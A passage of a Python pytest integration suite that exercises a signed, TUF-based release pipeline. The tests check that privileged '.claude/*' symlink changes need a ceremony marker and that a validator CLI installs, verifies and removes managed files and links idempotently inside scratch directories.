            site_lock_path=ws.site_lock_path,
            output_dir=ja_dir,
            site_repo=cap.SITE_REPO,
            head_commit=head,
            head_tree=head_tree,
            job_a_run_id=ja_run,
        )
        life.job_a_dirs[n] = ja_dir
        life.goals[n] = json.loads((ja_dir / "targets" / f"{ws.host.host_id}.goal.json").read_bytes())
        manifest = ja_dir / "job-a-manifest.json"

        bootstrap: Path | None = None
        if n == 1:
            bootstrap = self.d / "bootstrap.json"
            bootstrap.write_bytes(
                _sign_jcs_doc(
                    {
                        "schema_version": 1,
                        "attestation_kind": "job-b-prime-first-release-bootstrap",
                        "site_repo": cap.SITE_REPO,
                        "head_commit": head,
                        "job_b_prime_run_id": bp_run,
                        "tendcf_url": cap.TENDCF_URL,
                        "tendcf_branch": "master",
                        "resolved_tendcf_rev": self.rev,
                        "resolved_tendcf_tree": self.tree,
                        "resolved_at": _TUF.format_utc_timestamp(NOW - datetime.timedelta(minutes=2)),
                    },
                    self.att_s,
                )
            )

        common: dict[str, Any] = {
            "site_repo": cap.SITE_REPO,
            "gate_tools_tendcf_rev": self.rev,
            "expected_gate_tools_tree": self.tree,
            "base_trust_root_path": self.trust_root_p,
            "trusted_tuf_root_path": self.tuf_root_p,
            "site_lock_path": ws.site_lock_path,
            "manifest_path": manifest,
            "artifacts_dir": ja_dir,
            "previous_release_version": self.prev_version,
            "plugins_toml_path": ws.plugins_path,
            "pin_repos": {"tendcf": self.d / "tendcf-git"},
            "host_ceilings": {ws.host.host_key: 11},
            "require_host_ceilings": True,
            "expected_job_a_run_id": ja_run,
            "now": NOW,
        }
        if self.host_v11_facts is not None:
            common["host_v11_facts"] = self.host_v11_facts
        if self.prev_version == 0:
            common["first_release_bootstrap_path"] = bootstrap
            common["expected_bootstrap_run_id"] = bp_run
        else:
            common["previous_release_dir"] = self.prev_dir
            common["previous_hwm"] = self.prev_hwm
            common["previous_site_lock_path"] = ws.site_lock_path
            common["previous_plugins_toml_path"] = ws.plugins_path

        def run_bp(out: Path, marker: Path | None) -> Any:
            return _RP.run_job_b_prime(
                head_commit=head,
                head_tree=head_tree,
                base_commit=self.prev_merge,
                job_b_prime_run_id=bp_run,
                output_dir=out,
                attestation_signer=self.att_s,
                ceremony_marker_path=marker,
                **common,
            )

        marker: Path | None = None
        try:
            evaluation, _ = run_bp(self.d / f"jbp-{n}-plain", None)
        except _RP.ReleasePipelineError as exc:
            if "privileged_hunks_or_policy_tree_changed" not in str(exc):
                raise
            life.unmarked_refusals[n] = str(exc)
            probe = self._write_marker(self.d / f"cm-{n}-probe.json", n=n, head=head, preview_sha="sha256:" + "00" * 32)
            with pytest.raises(_RP.ReleasePipelineError) as probe_err:
                run_bp(self.d / f"jbp-{n}-probe", probe)
            found = re.search(r"expected sha256:([0-9a-f]{64})", str(probe_err.value))
            assert found is not None, str(probe_err.value)
            marker = self._write_marker(self.d / f"cm-{n}.json", n=n, head=head, preview_sha="sha256:" + found.group(1))
            evaluation, _ = run_bp(self.d / f"jbp-{n}-marked", marker)
            bp_out = self.d / f"jbp-{n}-marked"
        else:
            bp_out = self.d / f"jbp-{n}-plain"

        review = self.d / f"human-review-{n}.json"
        review.write_bytes(
            _sign_jcs_doc(
                {
                    "schema_version": 1,
                    "attestation_kind": "human-preview-approval",
                    "site_repo": cap.SITE_REPO,
                    "head_commit": head,
                    "head_tree": head_tree,
                    "job_a_run_id": ja_run,
                    "job_b_prime_run_id": bp_run,
                    "preview_sha256": evaluation.preview_sha256,
                    "approved_at": _TUF.format_utc_timestamp(NOW - datetime.timedelta(minutes=1)),
                    "expires_at": _TUF.format_utc_timestamp(NOW + datetime.timedelta(hours=12)),
                },
                self.cer_s,
            )
        )
        rel_dir = self.d / f"release-{n}"
        b_common = {k: v for k, v in common.items() if k != "now"}
        verified = _RP.run_job_b(
            approved_head_commit=head,
            merge_commit=merge,
            merged_tree=head_tree,
            output_release_dir=rel_dir,
            targets_signers=(self.tgt_s,),
            snapshot_signers=(self.snap_s,),
            timestamp_signers=(self.ts_s,),
            expected_base_commit=self.prev_merge,
            expected_job_b_prime_run_id=bp_run,
            approval_path=bp_out / "job-b-prime-approval.json",
            human_review_path=review,
            ceremony_marker_path=marker,
            now=NOW,
            **b_common,
        )
        assert verified.targets.version == n
        life.release_dirs[n] = rel_dir
        self.prev_version = n
        self.prev_dir = rel_dir
        self.prev_hwm = verified.next_high_water_mark
        self.prev_merge = merge


@pytest.fixture(scope="module")
def lifecycle(tmp_path_factory: pytest.TempPathFactory) -> SignedLifecycle:
    d = tmp_path_factory.mktemp("u03-lifecycle").resolve()
    ws = _make_workspace(d)
    life = SignedLifecycle(workdir=d, ws=ws)
    with pytest.MonkeyPatch.context() as mp:
        mp.delenv("TENDCF_DIR", raising=False)
        pipe = _Pipeline(d, ws)
        for n in cap.RELEASES:
            pipe.release(n, life)
    life.root_json = d / "root.json"
    life.root_json.write_bytes(pipe.tuf_root_bytes)
    life.confirmed_domains = tuple(
        sorted(
            name
            for name, body in life.goals[1]["domains"].items()
            if isinstance(body, dict) and body.get("coverage") == "comprehensive"
        )
    )
    return life


def test_d0_signed_releases_are_versioned_tree_bound_and_gate5_demands_opt_in(lifecycle: SignedLifecycle) -> None:
    life = lifecycle
    host = life.ws.host
    assert sorted(life.release_dirs) == [1, 2, 3]
    for n in cap.RELEASES:
        assert life.goals[n]["schema_version"] == 11
        assert life.goals[n]["host"] == host.host_key
        assert (life.release_dirs[n] / f"{n}.targets.json").is_file()

    tree_id = cap.TREE_NAME
    _assert_single_writer_goal(life.goals[2], host, tree_id=tree_id, bundle=cap.BUNDLE)
    tree_hex = _ade_entries(life.goals[2])["artifact-tree"][tree_id]["sha256"].split(":", 1)[1]
    blob_hex = _ade_entries(life.goals[2])["file"][host.abs_path(cap.HELPER_REL)]["content"]["blob"]["sha256"].split(":", 1)[1]
    assert (life.release_dirs[2] / "targets" / "trees" / f"sha256-{tree_hex}.tar").is_file()
    assert (life.release_dirs[2] / "targets" / "blobs" / f"sha256-{blob_hex}").read_bytes() == cap.HELPER_BYTES
    # Release 3 stages no trees/blobs at all (pure signed tombstones).
    assert not (life.release_dirs[3] / "targets" / "trees").exists()
    assert not (life.release_dirs[3] / "targets" / "blobs").exists()

    # Privileged `.claude/*` symlink hunks are refused by Gate 5 until an explicit ceremony marker admits them.
    assert 2 in life.unmarked_refusals
    assert "privileged_hunks_or_policy_tree_changed" in life.unmarked_refusals[2]
    assert 3 in life.unmarked_refusals


def test_d0b_gate5_ordinary_file_change_needs_no_marker_but_capsule_symlink_does(tmp_path: Path) -> None:
    """Gate 5 with a canonical synthetic home and matching authenticated v11 host facts.

    Holding the policy tree, the helper file and every other artifact fixed, an ordinary user-scope file
    (`.local/libexec/*`) added under the canonical `/Users/<owner>` home passes with NO ceremony marker,
    while adding the capsule `.claude/*` symlinks on top is refused as a privileged hunk (until a marker admits it).
    """
    d = tmp_path.resolve()
    owner = "capsuleowner"
    synthetic_home = f"/Users/{owner}"  # a string only: Job A/B' never touch the filesystem for it
    host = cap.CapsuleHost(host_key=HOST_KEY, owner=owner, group=CUR_GROUP, home=synthetic_home)
    ws = cap.build_ops_workspace(
        d / "ops", host=host, owner_key=OWNER_KEY, policy_sha=cap.policy_tree_sha256(), with_public=False
    )
    facts = {HOST_KEY: {"user_homes": {owner: {"home": synthetic_home, "uid": 501}}, "extra_state_dirs": []}}
    life = SignedLifecycle(workdir=d, ws=ws)

    def release1_tombstones(w: Any, rev: str, tree: str) -> None:
        cap.select_release(w, 1, tendcf_rev=rev, tendcf_tree=tree)

    def release2_plus_helper_file(w: Any, rev: str, tree: str) -> None:
        # Release-1 body plus exactly one ordinary file under `.local/libexec`; nothing privileged changes.
        cap.select_release(w, 1, tendcf_rev=rev, tendcf_tree=tree)
        (w.private_dir / "blobs").mkdir(parents=True, exist_ok=True)
        (w.private_dir / cap.HELPER_BLOB_REL).write_bytes(cap.HELPER_BYTES)
        helper = "files:\n" + cap._entry_yaml(
            "files",
            state="present",
            domain=cap.DOMAIN,
            bundle=cap.BUNDLE,
            home_path=cap.HELPER_REL,
            extra=f'mode: "0755"\nsource: {cap.HELPER_BLOB_REL}\nconflict_policy: refuse',
            host_id=w.host.host_id,
        )
        scope = w.private_dir / "user-scope.yml"
        scope.write_text(scope.read_text(encoding="utf-8") + helper + "\n", encoding="utf-8")

    def release3_capsule_symlinks(w: Any, rev: str, tree: str) -> None:
        # Same helper file and policy; the capsule tree and its two `.claude/*` symlinks are now added.
        # The two legacy tombstones stay byte-identical to release 2, so the capsule symlinks (plus their
        # tree) are the ONLY privileged difference: a dropped tombstone would itself force a marker.
        cap.select_release(w, 2, tendcf_rev=rev, tendcf_tree=tree)
        legacy_rels = (cap.LEGACY_SKILL_LINK_REL, cap.LEGACY_HOOK_LINK_REL)
        _, legacy_links = cap._tombstones_yaml(
            legacy_rels, kind_by_rel=dict.fromkeys(legacy_rels, "symlinks"), host_id=w.host.host_id
        )
        scope = w.private_dir / "user-scope.yml"
        text = scope.read_text(encoding="utf-8")
        assert text.count("\nsymlinks:\n") == 1
        legacy_entries = legacy_links.split("symlinks:\n", 1)[1]
        scope.write_text(text.replace("\nsymlinks:\n", "\nsymlinks:\n" + legacy_entries, 1), encoding="utf-8")

    with pytest.MonkeyPatch.context() as mp:
        mp.delenv("TENDCF_DIR", raising=False)
        pipe = _Pipeline(d, ws, host_v11_facts=facts)
        pipe.release(1, life, prepare=release1_tombstones)
        pipe.release(2, life, prepare=release2_plus_helper_file)
        pipe.release(3, life, prepare=release3_capsule_symlinks)

    # The ordinary-file release never needed a ceremony marker; the symlink release did.
    assert 2 not in life.unmarked_refusals, life.unmarked_refusals.get(2)
    assert 3 in life.unmarked_refusals
    assert "privileged_hunks_or_policy_tree_changed" in life.unmarked_refusals[3]
    # Helper and policy really were held fixed across the two releases under test.
    goal2, goal3 = life.goals[2], life.goals[3]
    helper_abs = host.abs_path(cap.HELPER_REL)
    assert _ade_entries(goal2)["file"][helper_abs] == _ade_entries(goal3)["file"][helper_abs]
    others = lambda g: {k: v for k, v in g["domains"].items() if k != cap.DOMAIN}  # noqa: E731
    assert others(goal2) == others(goal3), "policy and every other domain must be identical across the pair"

    def policy_digest(goal: dict[str, Any]) -> list[str]:
        found = [
            body["entries"]["policy-tree"]["tree"]["sha256"]
            for body in goal["domains"].values()
            if isinstance(body, dict) and "policy-tree" in body.get("entries", {})
        ]
        assert found, "goal carries no policy-tree entry"
        return found

    assert policy_digest(goal2) == policy_digest(goal3) == [cap.policy_tree_sha256()]
    # The ONLY symlink ids that differ are the two capsule symlinks: tombstones in R2, tree-bound in R3.
    links2, links3 = _ade_entries(goal2)["symlink"], _ade_entries(goal3)["symlink"]
    assert set(links2) == set(links3), "no tombstone may be added or dropped between release 2 and release 3"
    changed = {k for k in links2 if links2[k] != links3[k]}
    assert changed == {host.abs_path(cap.SKILL_LINK_REL), host.abs_path(cap.HOOK_LINK_REL)}
    for rel in (cap.SKILL_LINK_REL, cap.HOOK_LINK_REL):
        assert links2[host.abs_path(rel)] == {"state": "absent"}
        assert "target" in links3[host.abs_path(rel)]
    for rel in (cap.LEGACY_SKILL_LINK_REL, cap.LEGACY_HOOK_LINK_REL):
        assert links2[host.abs_path(rel)] == links3[host.abs_path(rel)] == {"state": "absent"}
    # Every other entry kind (files, link writers, ...) is byte-identical; only symlinks and the artifact tree move.
    e2, e3 = _ade_entries(goal2), _ade_entries(goal3)
    assert {k for k in {*e2, *e3} if e2.get(k) != e3.get(k)} == {"symlink", "artifact-tree"}
    assert "artifact-tree" not in e2 and cap.TREE_NAME in e3["artifact-tree"]


class _Device:
    """Drives the real pure-stdlib `tools/tendcf_validate.py` CLI under `python3 -I -S -W error`."""

    def __init__(
        self,
        life: SignedLifecycle,
        state: Path,
        anchor: Path | None,
        sentinel_home: Path,
        *,
        tmpdir: Path,
        simulated_anchor: bool,
    ) -> None:
        self.life = life
        self.state = state
        self.anchor = anchor
        self.tmpdir = tmpdir
        self.env = {
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "HOME": os.fspath(sentinel_home),
            "TMPDIR": os.fspath(tmpdir),
            "TENDCF_ALLOW_TEST_CLOCK": "1",
        }
        if simulated_anchor:
            # Test-only (AGENTS.md (d)): the scratch anchor shares a filesystem with the scratch state.
            self.env["TENDCF_ALLOW_SIMULATED_ANCHOR"] = "1"

    def run(self, *args: str, ok: bool = True) -> tuple[int, dict[str, Any]]:
        proc = subprocess.run(
            [sys.executable, "-I", "-S", "-W", "error", os.fspath(TOOLS_DIR / "tendcf_validate.py"), *args],
            capture_output=True,
            text=True,
            env=self.env,
            timeout=120,
            check=False,
        )
        if ok:
            assert proc.returncode == 0, f"args={args}\nstdout={proc.stdout}\nstderr={proc.stderr}"
            assert proc.stderr == "", f"unexpected stderr for {args}: {proc.stderr!r}"
            return proc.returncode, json.loads(proc.stdout)
        assert proc.returncode != 0, f"expected failure for {args}\nstdout={proc.stdout}"
        return proc.returncode, json.loads(proc.stderr or proc.stdout)

    def init(self, *, consent: bool) -> dict[str, Any]:
        assert self.life.root_json is not None
        args = [
            "init",
            "--state-dir", os.fspath(self.state),
            "--bootstrap-root", os.fspath(self.life.root_json),
            "--host-id", self.life.ws.host.host_id,
            "--host-key", self.life.ws.host.host_key,
            "--max-schema-version", "11",
            "--expected-supervisor", "launchd",
            "--now", NOW_S,
        ]
        if consent:
            assert self.anchor is not None
            args += ["--bootstrap-owner-key", OWNER_KEY, "--rollback-anchor", os.fspath(self.anchor)]
        return self.run(*args)[1]

    def confirm_args(self) -> list[str]:
        out: list[str] = []
        for dom in self.life.confirmed_domains:
            out += ["--confirmed-domain", dom]
        return out

    def adopt(self, n: int, *, first: bool) -> dict[str, Any]:
        """propose -> owner-signed record -> accept -> apply-user for release `n`; returns the apply-user report."""
        rel = os.fspath(self.life.release_dirs[n])
        confirm = self.confirm_args() if first else []
        _, prop = self.run("propose", "--state-dir", os.fspath(self.state), "--release-dir", rel, *confirm, "--now", NOW_S)
        assert prop["status"] == "proposed"
        record: dict[str, Any] = {
            "schema_version": 11,
            "record_kind": "per-change",
            "host": self.life.ws.host.host_key,
            "signer": OWNER_KEY,
            "sig_alg": "ed25519",
            "nonce": prop["nonce"],
            "approval_seq": n,
            "proposed_sha256": prop["proposed_sha256"],
            "briefing_sha256": prop["briefing_sha256"],
            "verdict": "accept",
            "ceremony_class": prop["ceremony_class"],
        }
        if prop.get("baseline_sha256"):
            record["baseline_sha256"] = prop["baseline_sha256"]
        body = _AE.jcs_dumps(record)
        record["signature"] = "ed25519-sig:" + _SIGNER.sign(SEED_OWNER, body).hex()
        rec_path = self.life.workdir / f"{self.state.parent.name}-record-{n}.json"
        rec_path.write_bytes(_AE.jcs_dumps(record))
        _, acc = self.run(
            "accept", "--state-dir", os.fspath(self.state), "--release-dir", rel,
            "--record", os.fspath(rec_path), *confirm, "--now", NOW_S,
        )
        assert acc["status"] == "applied"
        _, applied = self.run("apply-user", "--state-dir", os.fspath(self.state), "--now", NOW_S)
        assert applied["status"] == "applied"
        assert not any(self.tmpdir.iterdir()), "validator leaked temporary files into TMPDIR"
        return applied

    def doctor(self) -> dict[str, Any]:
        return self.run("doctor", "--state-dir", os.fspath(self.state), "--now", NOW_S)[1]


def _fresh_dirs(life: SignedLifecycle, tag: str) -> tuple[Path, Path, Path, Path, Path]:
    """Scratch `(state_dir, anchor_file, sentinel_home, legacy_checkout, tmpdir)` for one lifecycle run."""
    base = life.workdir / f"run-{tag}"
    state = base / "state"
    state.mkdir(parents=True, mode=0o700)
    anchor_dir = base / "anchor"
    anchor_dir.mkdir(mode=0o700)
    sentinel = base / "sentinel-home"
    sentinel.mkdir()
    tmpdir = base / "tmp"
    tmpdir.mkdir(mode=0o700)
    return state, anchor_dir / "anchor.json", sentinel, base / "src" / "djbclark-ade", tmpdir


def _reset_home(life: SignedLifecycle, legacy_checkout: Path) -> dict[str, Path]:
    home = Path(life.ws.host.home)
    if home.exists():
        shutil.rmtree(home)
    home.mkdir()
    return cap.prepare_legacy_home(home, legacy_checkout=legacy_checkout)


# `init` creates an empty `gen/`; promotion would add these (or populate `gen/`).
PROMOTION_NAMES = ("hwm.json", "current", "blobs", "generations", "managed-links.tsv")


def _parse_ledger(text: str) -> set[tuple[str, ...]]:
    """Strictly parse `managed-links.tsv` data rows (as `state1_vm._parse_managed_links_tsv`): 7 columns, no duplicates."""
    rows: set[tuple[str, ...]] = set()
    for lineno, line in enumerate(text.splitlines(), start=1):
        if not line or line.startswith("#"):
            continue
        cols = line.split("\t")
        assert len(cols) in (6, 7), f"managed-links.tsv:{lineno}: expected 6 or 7 TSV columns, got {len(cols)}"
        row = tuple(cols) + ("",) * (7 - len(cols))
        assert row not in rows, f"managed-links.tsv:{lineno}: duplicate row for {cols[0]!r}"
        rows.add(row)
    return rows


def test_d1_isolated_verify_and_apply_dry_run_leave_no_persistent_change_in_monitored_paths(
    lifecycle: SignedLifecycle,
) -> None:
    """Persistent-change evidence only: every path under the fixture workdir except the scratch state dir.

    The validator may create (and must remove) a TemporaryDirectory and takes the scratch state lock;
    TMPDIR is pointed at a monitored scratch directory so a leaked staging dir would show. The sibling
    state dir is a never-configured sentinel, not a command destination.
    """
    life = lifecycle
    state, _anchor, sentinel, checkout, tmpdir = _fresh_dirs(life, "preview")
    legacy = _reset_home(life, checkout)
    home = Path(life.ws.host.home)
    base = life.workdir / "run-preview"
    sibling_state = base / "sibling-state-never-a-command-destination"
    sibling_state.mkdir(mode=0o700)
    (sibling_state / "sentinel").write_text("sibling\n", encoding="utf-8")

    # Preview-only device: no consent, no anchor, no simulated-anchor opt-in.
    dev = _Device(life, state, None, sentinel, tmpdir=tmpdir, simulated_anchor=False)
    dev.init(consent=False)
    init_names = {p.name for p in state.iterdir()}
    assert not (init_names & set(PROMOTION_NAMES)), init_names
    assert not any((state / "gen").iterdir()), "init must leave gen/ empty"
    state_rel = os.fspath(state.relative_to(life.workdir))
    # Scratch-state evidence: the documented `lock` file is the only allowed effect; any stray file/dir
    # left in `state/` or its subdirectories (e.g. `staging/`) by `verify` / `apply --dry-run` must fail.
    state_baseline = _tree_snapshot(state, exclude=("lock",))

    def monitored() -> dict[str, Any]:
        return _tree_snapshot(life.workdir, exclude=(state_rel,))

    def assert_not_promoted(label: str) -> None:
        names = {p.name for p in state.iterdir()}
        assert not (names & set(PROMOTION_NAMES)), f"{label}: promoted {names & set(PROMOTION_NAMES)}"
        assert names <= init_names | {"lock"}, f"{label}: unexpected scratch-state entries {names - init_names}"
        assert not any((state / "gen").iterdir()), f"{label}: gen/ was populated (a generation was promoted)"
        assert not any(tmpdir.iterdir()), f"{label}: TMPDIR not clean: {sorted(p.name for p in tmpdir.iterdir())}"
        assert _tree_snapshot(state, exclude=("lock",)) == state_baseline, f"{label}: scratch state tree changed"

    baseline = monitored()
    assert home.name in {p.name for p in life.workdir.iterdir()}  # the home is inside the monitored fixture
    for n in cap.RELEASES:
        rel = life.release_dirs[n]
        goal_sha = hashlib.sha256((rel / "targets" / f"{life.ws.host.host_id}.goal.json").read_bytes()).hexdigest()

        _, verified = dev.run("verify", "--state-dir", os.fspath(state), "--release-dir", os.fspath(rel), "--now", NOW_S)
        assert monitored() == baseline, f"release {n}: `verify` changed monitored paths"
        assert_not_promoted(f"release {n} verify")

        _, dry = dev.run(
            "apply", "--dry-run", "--state-dir", os.fspath(state), "--release-dir", os.fspath(rel), "--now", NOW_S
        )
        assert monitored() == baseline, f"release {n}: `apply --dry-run` changed monitored paths"
        assert_not_promoted(f"release {n} apply --dry-run")

        for report in (verified, dry):
            assert report["status"] == "dry_run", report
            assert report["new_version"] == n
            assert report["host_id"] == life.ws.host.host_id
            assert report["goal_sha256"] == goal_sha
    assert all(os.path.lexists(p) for p in legacy.values())


def _assert_released_stay_absent(home: Path, rels: tuple[str, ...], label: str) -> None:
    for rel in rels:
        assert not os.path.lexists(home / rel), f"{label}: {rel} must stay released"


def test_d2_vm_style_lifecycle_handoff_install_idempotence_and_signed_removal(lifecycle: SignedLifecycle) -> None:
    life = lifecycle
    host = life.ws.host
    state, anchor, sentinel, checkout, tmpdir = _fresh_dirs(life, "lifecycle")
    legacy = _reset_home(life, checkout)
    home = Path(host.home)
    state_real = state.resolve()
    dev = _Device(life, state, anchor, sentinel, tmpdir=tmpdir, simulated_anchor=True)
    dev.init(consent=True)

    unmanaged_before = legacy["unmanaged"].read_bytes()
    paseo_target = legacy["paseo_target"]
    checkout_before = _tree_snapshot(checkout)
    assert unmanaged_before == cap.UNMANAGED_BYTES
    # Precondition: the imperative installer owns the ACTUAL takeover destinations Release 2 will claim.
    for rel, src in cap.IMPERATIVE_LINKS.items():
        assert os.readlink(home / rel) == os.fspath(checkout / src), rel
    assert {cap.SKILL_LINK_REL, cap.HOOK_LINK_REL} <= set(cap.RELEASED_AT_TRANSITION)

    # The harness can tell a still-owning writer from a released one (throwaway home, never the lifecycle home).
    control = life.workdir / "run-lifecycle" / "control-home"
    (control / ".claude" / "skills").mkdir(parents=True)
    (control / cap.SKILL_LINK_REL).symlink_to("/nonexistent/generation/steps")
    assert cap.run_imperative_installer(control, checkout, post_transition=True) == [cap.STILL_IMPERATIVE_REL]
    assert os.readlink(control / cap.SKILL_LINK_REL) == "/nonexistent/generation/steps"
    assert cap.SKILL_LINK_REL in cap.run_imperative_installer(control, checkout, post_transition=False)
    assert os.readlink(control / cap.SKILL_LINK_REL) == os.fspath(checkout / cap.IMPERATIVE_LINKS[cap.SKILL_LINK_REL])

    def run_writers(label: str) -> None:
        """Post-transition imperative installer and unrelated co-writer must both stay active but inert here."""
        assert cap.run_imperative_installer(home, checkout, post_transition=True) == [], label
        assert cap.run_cowriter(home, paseo_target) is False, label
        assert os.readlink(legacy["still_imperative"]) == os.fspath(checkout / cap.IMPERATIVE_LINKS[cap.STILL_IMPERATIVE_REL])
        assert os.readlink(legacy["paseo"]) == os.fspath(paseo_target)

    # ---- Release 1: imperative-installer G-6 handoff (tombstones release the takeover + retired links).
    dev.adopt(1, first=True)
    # Unrelated links must survive the adoption with their exact original targets before any writer control runs.
    assert os.readlink(legacy["paseo"]) == os.fspath(paseo_target)
    assert os.readlink(legacy["still_imperative"]) == os.fspath(checkout / cap.IMPERATIVE_LINKS[cap.STILL_IMPERATIVE_REL])
    _assert_released_stay_absent(home, cap.RELEASED_AT_TRANSITION, "after R1")
    assert _tree_snapshot(checkout) == checkout_before, "tombstones must remove links, never the checkout"
    assert legacy["unmanaged"].read_bytes() == unmanaged_before
    assert not os.path.lexists(home / cap.HELPER_REL)
    assert dev.doctor()["status"] == "ok"
    # Active-writer controls: delete the two unrelated links and prove each writer still re-creates its own.
    legacy["still_imperative"].unlink()
    legacy["paseo"].unlink()
    assert cap.run_imperative_installer(home, checkout, post_transition=True) == [cap.STILL_IMPERATIVE_REL]
    assert cap.run_cowriter(home, paseo_target) is True
    _assert_released_stay_absent(home, cap.RELEASED_AT_TRANSITION, "installer run after R1")
    run_writers("after R1")
    assert dev.doctor()["status"] == "ok"

    # ---- Release 2: install the single-writer capsule onto the released destinations.
    dev.adopt(2, first=False)
    entries = _ade_entries(life.goals[2])
    tree_sha = entries["artifact-tree"][cap.TREE_NAME]["sha256"]
    tree_hex = tree_sha.split(":", 1)[1]
    blob_hex = entries["file"][host.abs_path(cap.HELPER_REL)]["content"]["blob"]["sha256"].split(":", 1)[1]
    helper = home / cap.HELPER_REL
    assert helper.is_file() and not helper.is_symlink()
    assert helper.stat().st_mode & 0o7777 == 0o755
    assert hashlib.sha256(helper.read_bytes()).hexdigest() == blob_hex
    assert helper.read_bytes() == cap.HELPER_BYTES

    generation = state_real / "generations" / f"sha256-{tree_hex}"
    expected_targets = {
        cap.SKILL_LINK_REL: generation / cap.SKILL_RELPATH,
        cap.HOOK_LINK_REL: generation / cap.HOOK_RELPATH,
    }
    for rel, expected in expected_targets.items():
        link = home / rel
        assert link.is_symlink()
        assert os.readlink(link) == os.fspath(expected)
        # Strict resolution (no intermediate redirect) lands exactly on the digest/member path under canonical state.
        assert link.resolve(strict=True) == expected, rel
        for ancestor in (expected, *expected.parents):
            assert not (ancestor / ".git").exists(), f"{expected} sits inside a Git checkout ({ancestor})"
    assert (expected_targets[cap.SKILL_LINK_REL] / "SKILL.md").read_bytes() == cap.SKILL_BYTES
    skill_leaf = generation / cap.SKILL_RELPATH / "SKILL.md"
    # Strictly resolve the leaf too (like the hook), so a symlinked SKILL.md with identical bytes cannot pass.
    assert (home / cap.SKILL_LINK_REL / "SKILL.md").resolve(strict=True) == skill_leaf
    assert not skill_leaf.is_symlink()
    assert (home / cap.SKILL_LINK_REL / "SKILL.md").read_bytes() == cap.SKILL_BYTES
    assert expected_targets[cap.HOOK_LINK_REL].read_bytes() == cap.HOOK_TREE_BYTES

    # The installed hook is actually invocable through its symlink (executable bit survived staging).
    hook_run = subprocess.run([os.fspath(home / cap.HOOK_LINK_REL)], capture_output=True, check=False, timeout=30)
    assert hook_run.returncode == 0, hook_run.stderr
    assert hook_run.stdout == cap.HOOK_STDOUT
    helper_run = subprocess.run([os.fspath(helper)], capture_output=True, check=False, timeout=30)
    assert helper_run.returncode == 0

    # Exact ledger: one row per managed link with destination, domain, tree id, digest, member, target, owner.
    rows_r2 = _parse_ledger((state / "managed-links.tsv").read_text(encoding="utf-8"))
    assert rows_r2 == {
        (
            host.abs_path(rel),
            cap.DOMAIN,
            cap.TREE_NAME,
            tree_sha,
            relpath,
            os.fspath(expected_targets[rel]),
            host.owner,
        )
        for rel, relpath in ((cap.SKILL_LINK_REL, cap.SKILL_RELPATH), (cap.HOOK_LINK_REL, cap.HOOK_RELPATH))
    }
    healthy = dev.doctor()
    assert healthy["status"] == "ok"
    assert healthy["finding_count"] == 0
    assert legacy["unmanaged"].read_bytes() == unmanaged_before
    # The post-transition imperative installer and the co-writer leave the claimed destinations untouched.
    before_writers = _tree_snapshot(home)
    run_writers("after R2")
    assert _tree_snapshot(home) == before_writers

    # Idempotent double convergence: a second `apply-user` leaves home, ledger and state byte-identical.
    before_home = _tree_snapshot(home)
    before_state = _tree_snapshot(state)
    ledger_bytes = (state / "managed-links.tsv").read_bytes()
    _, again = dev.run("apply-user", "--state-dir", os.fspath(state), "--now", NOW_S)
    assert again["status"] == "applied"
    assert _tree_snapshot(home) == before_home
    assert (state / "managed-links.tsv").read_bytes() == ledger_bytes
    assert {k: v for k, v in _tree_snapshot(state).items() if k != "lock"} == {
        k: v for k, v in before_state.items() if k != "lock"
    }

    # ---- Release 3: signed removal (explicit tombstones), co-writer and unmanaged data preserved.
    dev.adopt(3, first=False)
    for rel in (cap.HELPER_REL, cap.SKILL_LINK_REL, cap.HOOK_LINK_REL):
        assert not os.path.lexists(home / rel), rel
    assert _parse_ledger((state / "managed-links.tsv").read_text(encoding="utf-8")) == set()
    assert legacy["unmanaged"].read_bytes() == unmanaged_before
    assert _tree_snapshot(checkout) == checkout_before
    run_writers("after R3")
    _assert_released_stay_absent(home, cap.RELEASED_AT_TRANSITION, "installer run after R3")
    assert dev.doctor()["status"] == "ok"
